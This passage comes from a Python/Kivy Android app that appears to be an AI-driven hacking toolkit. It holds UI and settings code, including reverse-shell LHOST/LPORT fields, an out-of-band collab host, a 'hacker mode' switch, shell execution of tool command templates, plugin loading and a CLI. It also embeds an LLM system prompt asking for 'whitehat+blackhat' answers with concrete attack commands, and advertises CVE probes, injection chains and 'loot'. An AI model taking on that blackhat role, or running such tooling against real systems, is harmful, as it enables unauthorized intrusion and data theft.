                            "Wordlists yahan se sync hoti hain.", MUTED, 11, dp(56)))
        root.add_widget(btn("⚒ HAMMER chalao", self._hammer, ACCENT, "#ffffff"))
        items = BoxLayout(orientation="vertical", size_hint_y=None, spacing=dp(3))
        items.bind(minimum_height=items.setter("height"))
        for n in sorted(TOOLS):
            mode, _ = find_tool_location(n)
            items.add_widget(lab(f"{'✔' if mode else '·'} {n}", GREEN if mode else MUTED, 10, dp(24)))
        sc = ScrollView(do_scroll_x=False)
        sc.add_widget(items)
        root.add_widget(sc)
        return root

    def _view_reports(self):
        root = BoxLayout(orientation="vertical", padding=dp(6))
        sc = ScrollView()
        box = BoxLayout(orientation="vertical", size_hint_y=None, spacing=dp(2))
        box.bind(minimum_height=box.setter("height"))
        for f in sorted(REPORTS_DIR.glob("*"), reverse=True)[:200]:
            box.add_widget(btn(f.name, lambda p=f: open_file(p), CARD, TEXT, dp(38), 10))
        if not any(REPORTS_DIR.glob("*")):
            box.add_widget(lab("(abhi koi report nahi)", MUTED, 11, dp(30)))
        sc.add_widget(box)
        root.add_widget(sc)
        return root

    def _view_settings(self):
        root = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6))
        sc = ScrollView()
        box = BoxLayout(orientation="vertical", size_hint_y=None, spacing=dp(6))
        box.bind(minimum_height=box.setter("height"))

        def row(label, widget):
            r = BoxLayout(size_hint_y=None, height=dp(44))
            r.add_widget(lab(label, TEXT, 12, dp(44)))
            r.add_widget(widget)
            box.add_widget(r)

        self.sp_lang = Spinner(text=self.lang, values=LANGS, size_hint_x=None, width=dp(160))
        self.sp_lang.bind(text=lambda w, v: self._set("lang", v))
        row("زبان / language", self.sp_lang)

        sw_sir = Switch(active=self.address_sir)
        sw_sir.bind(active=lambda w, v: self._set("address_sir", v))
        row('"سر" keh kar bulayein', sw_sir)

        sw_voice = Switch(active=self.narrate_urdu)
        sw_voice.bind(active=lambda w, v: self._set("narrate_urdu", v))
        row("awaaz narration", sw_voice)

        sw_verify = Switch(active=self.verify_on)
        sw_verify.bind(active=lambda w, v: setattr(self, "verify_on", v))
        row("findings verify", sw_verify)

        sw_hack = Switch(active=self.hacker_mode)
        sw_hack.bind(active=lambda w, v: self._toggle_hacker(v))
        row("⚔ hacker mode", sw_hack)

        self.ti_lhost = TextInput(text=self.lhost, multiline=False, size_hint_x=None,
                                  width=dp(200))
        row("LHOST", self.ti_lhost)
        self.ti_lport = TextInput(text=self.lport, multiline=False, size_hint_x=None,
                                  width=dp(100))
        row("LPORT", self.ti_lport)
        self.ti_collab = TextInput(text=self.collab, multiline=False, size_hint_x=None,
                                   width=dp(200))
        row("OOB / collab host", self.ti_collab)
        box.add_widget(btn("💾 save LHOST/LPORT/OOB", self._save_lhost, ACCENT, "#ffffff"))
        box.add_widget(btn("⋮ AI provider vault", lambda: ProviderVault(self).open(),
                           CARD, CYAN))
        sc.add_widget(box)
        root.add_widget(sc)
        return root

    def _view_about(self):
        root = BoxLayout(orientation="vertical", padding=dp(14))
        sc = ScrollView(do_scroll_x=False)
        about_text = Label(
            text=(f"{APP_NAME}\nv{VERSION}\n{ENGINE}\n\n"
                  "100% internet engine — koi termux / x11 / proot nahi.\n"
                  "Baseline-diff recon + 30 CVE probes + injection suite + chains + loot.\n\n"
                  f"{COPYRIGHT}"),
            color=hx(TEXT), font_size=sp(12), size_hint_y=None,
            halign="left", valign="top", text_size=(Window.width - dp(40), None))
        about_text.bind(width=lambda w, v: setattr(w, "text_size", (max(dp(10), v), None)))
        about_text.bind(texture_size=lambda w, v: setattr(w, "height", v[1]))
        sc.add_widget(about_text)
        root.add_widget(sc)
        return root

    # ---------------------------------------------------------- pump
    def _pump(self, _dt):
        # FIX: koi bhi handler exception pump ko na mare (warna UI freeze)
        try:
            while True:
                try:
                    it = self.q.get_nowait()
                except queue.Empty:
                    break
                kind = it[0]
                try:
                    if kind == "LOG":
                        self._append_console(it[1], it[2])
                    elif kind == "TASK":
                        self._task_render(it[1], it[2])
                    elif kind == "CHAT":
                        self._chat_show(it[1], it[2])
                    elif kind == "DETAIL":
                        lbl = self.detail_labels.get(it[1])
                        if lbl is not None:
                            lbl.text = str(it[2][0])
                    elif kind == "NET":
                        self.net_ok = bool(it[1])
                        self.net_lbl.text = "● ONLINE" if self.net_ok else "● OFFLINE"
                        self.net_lbl.color = hx(GREEN if self.net_ok else RED)
                    elif kind == "LOGIN":
                        self._login_editor(it[1], it[2])
                    elif kind == "FINDING":
                        self._finding_ui(it[1], it[2])
                    elif kind == "MISSION":
                        self._mission_ui(it[1], it[2])
                except Exception as e:
                    try:
                        self._append_console(f"[ui] {kind}: {e}", "err")
                    except Exception:
                        pass
        except Exception:
            pass

    def _append_console(self, msg, tag="out"):
        self.console.text += f"{msg}\n"
        self.cscroll.scroll_y = 0

    def _mission_ui(self, ev, m):
        if ev == "begin":
            m.running = True
            self.mission = m
            self.kind_lbl.text = f"target: {m.target} ({m.kind})"
            self.phase_lbl.text = f"phase: {m.phase}"
        else:
            m.running = False
            self.ai_stop = False
            self.phase_lbl.text = "phase: done"
            r = m.risk
            self.risk_lbl.text = f"risk: {r} / 100"
            self.risk_lbl.color = hx(GREEN if r < 30 else ORANGE if r < 65 else RED)

    def _finding_ui(self, f, action):
        if action == "add":
            self.findings.append(f)
            if hasattr(self, "flist"):
                self.flist.add_widget(self._finding_row(f))
            if hasattr(self, "fcount"):
                self.fcount.text = f"findings: {len(self.findings)}"
        if hasattr(self, "risk_lbl") and self.mission:
            self.risk_lbl.text = f"risk: {self.mission.risk} / 100"

    def _chat_show(self, who, text):
        if hasattr(self, "ai_out"):
            self.ai_out.text += f"\n{who}▸ {text}\n"
        if who != "YOU" and text:
            self.last_ai_reply = text
            self.voice.last_spoken_text = text

    def _clear_ai(self):
        if hasattr(self, "ai_out"):
            self.ai_out.text = ""

    # ---------------------------------------------------------- app api
    def log(self, msg, tag="out"):
        self.q.put(("LOG", str(msg), tag))

    def say(self, key, tag="info", **kw):
        entry = MSG.get(key, {})
        ur, en, roman = entry.get("ur", key), entry.get("en", ""), entry.get("roman", "")
        try:
            ur = ur.format(**kw) if kw else ur
            en = en.format(**kw) if kw else en
            roman = roman.format(**kw) if kw else roman
        except Exception:
            pass
        self.log(f"🔊 {ur}" + (f"   ·   {en}" if en else ""), tag)
        if self.narrate_urdu:
            self.voice.say_localized(ur=ur, roman=roman, en=en)

    def chat_push(self, who, text):
        self.q.put(("CHAT", who, text))

    def push_detail(self, k, v, col=None):
        self.q.put(("DETAIL", k, (v, col)))

    def on_finding(self, m, f):
        self.q.put(("FINDING", f, "add"))

    def on_finding_update(self, m, f):
        self.q.put(("FINDING", f, "update"))

    def begin_mission(self, m):
        self.q.put(("MISSION", "begin", m))

    def end_mission(self, m):
        self.q.put(("MISSION", "end", m))

    def open_login_editor(self, url, html=""):
        self.q.put(("LOGIN", url, html or ""))

    def _login_editor(self, url, html):
        try:
            if self.login_win is not None:
                self.login_win.dismiss()
        except Exception:
            pass
        self.login_win = LoginEditor(self, url, html)
        self.login_win.open()

    def new_task(self, name):
        self.task_seq += 1
        self.tasks[self.task_seq] = {"name": name, "status": "queued"}
        return self.task_seq

    def task_msg(self, tid, status):
        t = self.tasks.get(tid)
        if t:
            t["status"] = status

    def _task_render(self, tid, status):
        t = self.tasks.get(tid)
        if not t:
            return
        t["status"] = status
        icon = {"running": "▶", "done": "✔", "fail": "✘", "skip": "·"}.get(status, "○")
        if status in ("done", "fail", "skip"):
            self.log(f"{icon} {t['name']}", "ok" if status == "done" else
                     "err" if status == "fail" else "info")

    def exec_stream(self, cmd, tid, timeout=180):
        lines = []
        try:
            proc = subprocess.Popen(cmd, shell=True, executable=SHELL,
                                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                    text=True, bufsize=1)
        except Exception as e:
            self.log(f"سر، {e}", "err")
            return "", 1, False
        dead = time.time() + timeout
        try:
            for line in proc.stdout:
                if time.time() > dead:
                    proc.kill()
                    break
                s = ANSI.sub("", line.rstrip("\r\n"))
                lines.append(s)
                self.log(s)
            proc.wait(timeout=5)
        except Exception:
            try:
                proc.kill()
            except Exception:
                pass
        return "\n".join(lines), proc.returncode or 0, False

    def launch(self, binary):
        mode, loc = find_tool_location(binary)
        if not loc:
            self.log(f"سر، {binary} دستیاب نہیں (APK me pure engine chalta hai).", "warn")
            return
        subprocess.Popen(wrap_for_termux(loc, binary), shell=True, executable=SHELL,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.log(f"سر، {binary} چلا دیا۔", "ok")

    def ai_ready(self):
        return bool(self.llm.ready())

    def refresh_ai(self):
        n = len(self.llm.ready())
        if hasattr(self, "ai_lbl"):
            self.ai_lbl.text = f"AI:{n}" if n else "AI:no keys"
            self.ai_lbl.color = hx(GREEN if n else ORANGE)

    def in_scope(self, target):
        if not self.scope:
            return True
        h = host_of(target).lower()
        return any(h == s.lower() or h.endswith("." + s.lower()) for s in self.scope)

    def excluded(self, target):
        h = host_of(target).lower()
        return any(h == e.lower() or h.endswith("." + e.lower()) for e in self.exclude)

    def console_tail(self, chars=6000):
        return self.console.text[-chars:] if hasattr(self, "console") else ""

    # ---------------------------------------------------------- actions
    def start_combined(self):
        url_txt = self.url_var.text.strip() if hasattr(self, "url_var") else ""
        id_txt = self.id_var.text.strip() if hasattr(self, "id_var") else ""
        ai_txt = self.ai_var.text.strip() if hasattr(self, "ai_var") else ""
        if not url_txt and not id_txt and not ai_txt:
            toast("URL / ID / instruction likho")
            return
        parts = [ai_txt] if ai_txt else []
        if url_txt and url_txt.lower() not in ai_txt.lower():
            parts.append(url_txt)
        if id_txt and id_txt.lower() not in ai_txt.lower():
            parts.append(f"id {id_txt}")
        self._launch(" ".join(parts).strip(), fallback=url_txt or id_txt)

    def _launch(self, raw, fallback=""):
        if self.mission and self.mission.running:
            self.say("busy", "warn")
            return
        target, kind, flags = parse_objective(raw, fallback_target=fallback)
        if not target:
            toast("valid URL / domain / IP / ID chahiye")
            return
        if kind == "url":
            target = norm_url(target)
        if not self.in_scope(target) or self.excluded(target):
            self.say("scope_out", "warn", t=target)
            return
        self.ai_stop = False
        self.findings = []
        if hasattr(self, "flist"):
            self.flist.clear_widgets()
        st = load_settings()
        m = Mission(self, target, kind, st.get("depth", "Full"),
                    st.get("profile", "Normal"), self.lang)
        m.objective = raw
        m.flags = flags
        self.mission = m
        threading.Thread(target=m.run, daemon=True).start()

    def stop_ai(self):
        self.ai_stop = True
        if self.mission:
            self.mission.stop = True
        self.say("stopped", "warn")

    def ask_ai(self):
        qtxt = self.chat_var.text.strip() if hasattr(self, "chat_var") else ""
        if not qtxt:
            return
        self.chat_var.text = ""
        self._chat_show("YOU", qtxt)
        self.chat.append({"role": "user", "content": qtxt})
        if not self.ai_ready():
            self._chat_show("AI", "سر، پہلے ⋮ سے کم از کم ایک AI key ڈالیں۔")
            return

        def work():
            try:
                sys_p = (f"You are {APP_NAME} on Android with whitehat+blackhat skills. "
                         "Answer in the same language with concrete commands/steps.")
                _, ans = self.llm.complete([{"role": "system", "content": sys_p}] +
                                           self.chat[-6:], 450, 0.35)
                self.chat.append({"role": "assistant", "content": ans})
                self.q.put(("CHAT", "AI", ans))
            except Exception as e:
                self.q.put(("CHAT", "AI", f"خطا: {e}"))
        threading.Thread(target=work, daemon=True).start()

    def run_tool(self, entry):
        name, binary, tmpl, kind = entry
        if not tmpl:
            self.launch(binary)
            return
        arg = self.url_var.text.strip() if hasattr(self, "url_var") else ""
        if not arg:
            toast("pehle dashboard me target daalo")
            return
        m = self.mission or Mission(self, arg, kind, "Full", "Normal", self.lang)
        try:
            cmd = tmpl.format(**m.subs(kind, arg))
        except Exception as e:
            self.log(f"سر، command format: {e}", "err")
            return
        tid = self.new_task(name)
        self.log(f"$ {cmd}", "cmd")

        def work():
            out, code, _ = self.exec_stream(wrap_for_termux(cmd, binary), tid, 240)
            self.task_msg(tid, "done" if code == 0 else "fail")
            if out and self.mission:
                self.mission.record(out, name)
                self.mission.parse_output(name, out, arg)
        threading.Thread(target=work, daemon=True).start()

    def make_report(self):
        if not self.mission:
            toast("pehle mission chalao")
            return
        p = self.mission.write_reports()
        if p:
            open_file(p)

    def _hammer(self):
        threading.Thread(target=lambda: provision(True, self.log), daemon=True).start()
        toast("hammer chalu — wordlists sync")

    def _toggle_hacker(self, value=None):
        self.hacker_mode = bool(value) if value is not None else (not self.hacker_mode)
        self._set("hacker", self.hacker_mode)
        self.log(f"⚔ hacker mode {'ON' if self.hacker_mode else 'OFF'}", "warn")

    def _set(self, k, v):
        st = load_settings()
        st[k] = v
        save_settings(st)

    def _save_lhost(self):
        self.lhost = self.ti_lhost.text.strip()
        self.lport = self.ti_lport.text.strip() or "4444"
        self.collab = self.ti_collab.text.strip()
        st = load_settings()
        st.update({"lhost": self.lhost, "lport": self.lport, "collab": self.collab})
        save_settings(st)
        toast(f"LHOST {self.lhost}:{self.lport} · OOB {self.collab or '-'} saved")

    def voice_input(self, mode="auto"):
        def on_res(txt):
            if not txt:
                return
            self.log(f"🎤 {txt}", "cmd")
            if mode == "chat" and hasattr(self, "chat_var"):
                self.chat_var.text = txt
                self.ask_ai()
            else:
                self._launch(txt)
        self.voice.listen_once(on_res)

    def replay_voice(self):
        self.voice.replay(self.last_ai_reply or self.console_tail(400))

    def _clear(self):
        self.console.text = ""

    def _export(self):
        p = REPORTS_DIR / f"console_{int(time.time())}.txt"
        p.write_text(self.console.text, encoding="utf-8")
        self.log(f"سر، کنسول محفوظ: {p}", "ok")

    def load_plugins(self):
        self.plugins = {}
        if not PLUGIN_DIR.exists():
            return
        for f in PLUGIN_DIR.glob("*.py"):
            try:
                import importlib.util
                spec = importlib.util.spec_from_file_location(f"ibrar_plug_{f.stem}", f)
                mod = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(mod)
                if hasattr(mod, "register"):
                    class API:
                        def __init__(self, app):
                            self.app = app

                        def builtin(self, name, fn):
                            setattr(Mission, f"b_{name}", fn)
                            BUILTINS[name] = ("url", "vuln", 1)
                            self.app.plugins[name] = fn
                    mod.register(API(self))
                    self.log(f"سر، پلگ ان لوڈ: {f.name}", "ok")
            except Exception as e:
                self.log(f"سر، پلگ ان مسئلہ {f.name}: {e}", "warn")

    def _banner(self):
        self.log("═" * 46, "hl")
        self.log(f"  {APP_NAME}  v{VERSION}", "hl")
        self.log(f"  {ENGINE}", "info")
        self.log(f"  env: {'ANDROID APK' if IS_ANDROID else platform.system()}", "info")
        self.log("  pure python engine · baseline-diff · 100% internet", "info")
        self.log("═" * 46, "hl")
        self.log("dashboard me target + instruction likho.", "info")
        self.refresh_ai()

    def _usage_tick(self, _dt):
        # FIX: tick exception se schedule na toote
        try:
            if hasattr(self, "ai_lbl"):
                n = len(self.llm.ready())
                self.ai_lbl.text = f"AI:{n} · {self.llm.calls}c" if n else "AI:no keys"
        except Exception:
            pass

    def on_stop(self):
        try:
            st = load_settings()
            st.update({"narrate_urdu": self.narrate_urdu, "lang": self.lang,
                       "address_sir": self.address_sir, "verify": self.verify_on,
                       "hacker": self.hacker_mode, "lhost": self.lhost, "lport": self.lport,
                       "collab": self.collab})
            save_settings(st)
        except Exception:
            pass
        try:
            GATE.stop()
        except Exception:
            pass


# ============================================================ entry
def cli():
    cmd = sys.argv[1] if len(sys.argv) > 1 else ""
    log = lambda m, t="info": print(m)
    if cmd == "gate":
        print("online:", online(force=True), "| captive:", captive())
    elif cmd in ("provision", "install"):
        provision(True, log)
    elif cmd == "wordlists":
        pull_wordlists(log)
    elif cmd == "doctor":
        for n in sorted(TOOLS):
            ch, _ = find_tool_location(n)
            print(f"  {'✔' if ch else '✘'} {n:<14} {ch or 'MISSING'}")
    elif cmd == "intel":
        tgt = sys.argv[2] if len(sys.argv) > 2 else ""
        if not tgt:
            print("usage: main.py intel <target>")
            return
        kind = "email" if "@" in tgt else ("ip" if RE_IP.fullmatch(tgt) else
                                          ("url" if tgt.startswith("http") else "domain"))
        base = tgt if tgt.startswith("http") else f"https://{tgt}"

        class _A:
            UA_POOL = UA_POOL

        class _MM:
            app = _A()
            target, kind, base_url, collab = tgt, kind, base, ""

            def log(self, m, t="info"):
                print(m)

            def emit(self, *a, **k):
                pass

            def save_evidence(self, *a, **k):
                pass

            def loot_add(self, *a, **k):
                pass

            surface = set()
            net = Net(rps=15, concurrency=12)

            def sreq(self, url, **kw):
                return self.net.get(url, **kw)

        ctx = Ctx(_MM())
        ctx.base = base
        print(harvest(ctx, log).md())
    else:
        print("commands: gate | provision | doctor | wordlists | intel <target>")


def main():
    _boot_dirs()
    load_users()
    if len(sys.argv) > 1 and sys.argv[1] in ("gate", "provision", "install", "doctor",
                                             "wordlists", "intel"):
        cli()
        return
    App().run()


if __name__ == "__main__":
    main()
  